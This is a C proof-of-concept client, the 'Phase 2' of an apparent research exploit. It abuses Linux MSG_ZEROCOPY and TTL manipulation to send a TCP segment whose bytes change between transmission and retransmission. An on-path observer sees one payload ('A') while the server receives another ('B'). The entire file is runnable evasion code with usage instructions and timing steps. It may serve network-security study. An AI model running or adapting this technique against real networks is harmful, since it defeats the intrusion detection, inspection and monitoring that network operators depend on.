/* Phase 2: exploit MSG_ZEROCOPY to change the bytes of a segment between its
 * first (TTL=1, dropped-in-the-middle) transmission and its retransmission.
 *
 *   t=0      send 'A'*len with MSG_ZEROCOPY, IP_TTL=1  -> dies at the router
 *   t~200ms  first RTO retransmits 'A' with TTL=1        -> dies again
 *   t=300ms  rewrite the *pinned* pages to 'B', IP_TTL=64
 *   t~600ms  next RTO retransmits from the same pages    -> server gets 'B'
 *
 * The on-path observer therefore sees 'A', while the server receives 'B'.
 *
 * Usage: phase2_client <server-ip> <port> <len> <wait-ms-before-rewrite>
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <linux/errqueue.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <poll.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <time.h>
#include <unistd.h>

static double now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static int set_ttl(int fd, int ttl) {
    return setsockopt(fd, IPPROTO_IP, IP_TTL, &ttl, sizeof ttl);
}

int main(int argc, char **argv) {
    const char *ip = argc > 1 ? argv[1] : "10.0.2.2";
    int port = argc > 2 ? atoi(argv[2]) : 9000;
    int len = argc > 3 ? atoi(argv[3]) : 4096;
    double wait_ms = argc > 4 ? atof(argv[4]) : 300.0;

    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) { perror("socket"); return 1; }

    int one = 1;
    if (setsockopt(fd, SOL_SOCKET, SO_ZEROCOPY, &one, sizeof one) < 0)
        perror("SO_ZEROCOPY");
    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof one);
    int sndbuf = 1 << 20;
    setsockopt(fd, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof sndbuf);

    struct sockaddr_in a;
    memset(&a, 0, sizeof a);
    a.sin_family = AF_INET;
    a.sin_port = htons((unsigned short)port);
    inet_pton(AF_INET, ip, &a.sin_addr);

    double t0 = now();
    if (connect(fd, (void *)&a, sizeof a) < 0) { perror("connect"); return 1; }
    fprintf(stderr, "[client] connected t=%.3fs\n", now() - t0);

    /* Page-aligned, private anonymous mapping: these are the pages the
     * kernel will pin for zerocopy. */
    char *buf = mmap(NULL, (size_t)len, PROT_READ | PROT_WRITE,
                     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (buf == MAP_FAILED) { perror("mmap"); return 1; }
    memset(buf, 'A', (size_t)len);

    set_ttl(fd, 1);
    ssize_t n = send(fd, buf, (size_t)len, MSG_ZEROCOPY);
    fprintf(stderr, "[client] t=%.3fs send(MSG_ZEROCOPY, %d) -> %zd (%s)\n",
            now() - t0, len, n, n < 0 ? strerror(errno) : "ok");
    if (n < 0) return 1;

    /* Let the first copy hit the wire and die at the router.  Wait long
     * enough that at least one RTO also fires while TTL is still 1. */
    usleep((useconds_t)(wait_ms * 1000.0));

    /* Rewrite the very pages the kernel pinned, then let the next
     * retransmission reach the server. */
    memset(buf, 'B', (size_t)len);
    set_ttl(fd, 64);
    fprintf(stderr, "[client] t=%.3fs rewrote pinned buffer to 'B' and raised TTL to 64\n",
            now() - t0);

    /* Wait for the zerocopy completion (queued when the skb is ACKed). */
    int done = 0;
    for (int i = 0; i < 60 && !done; i++) {
        struct pollfd pfd = { .fd = fd, .events = POLLERR };
        int pr = poll(&pfd, 1, 100);
        if (pr <= 0) continue;

        char cbuf[512];
        char dbuf[512];
        struct iovec iov = { .iov_base = dbuf, .iov_len = sizeof dbuf };
        struct msghdr msg;
        memset(&msg, 0, sizeof msg);
        msg.msg_iov = &iov;
        msg.msg_iovlen = 1;
        msg.msg_control = cbuf;
        msg.msg_controllen = sizeof cbuf;

        ssize_t r = recvmsg(fd, &msg, MSG_ERRQUEUE);
        if (r < 0) continue;
        for (struct cmsghdr *cm = CMSG_FIRSTHDR(&msg); cm; cm = CMSG_NXTHDR(&msg, cm)) {
            if (cm->cmsg_level == SOL_IP && cm->cmsg_type == IP_RECVERR) {
                struct sock_extended_err *ee = (void *)CMSG_DATA(cm);
                fprintf(stderr, "[client] errqueue origin=%u type=%u code=%u info=%u\n",
                        ee->ee_origin, ee->ee_type, ee->ee_code, ee->ee_info);
                if (ee->ee_origin == SO_EE_ORIGIN_ZEROCOPY) done = 1;
            }
        }
    }

    struct tcp_info ti;
    socklen_t tl = sizeof ti;
    memset(&ti, 0, sizeof ti);
    if (getsockopt(fd, IPPROTO_TCP, TCP_INFO, &ti, &tl) == 0)
        fprintf(stderr, "[client] final state=%u total_retrans=%u unacked=%u\n",
                ti.tcpi_state, ti.tcpi_total_retrans, ti.tcpi_unacked);
    fprintf(stderr, "[client] done t=%.3fs zerocopy_completion=%s\n",
            now() - t0, done ? "yes" : "no");
    close(fd);
    return 0;
}
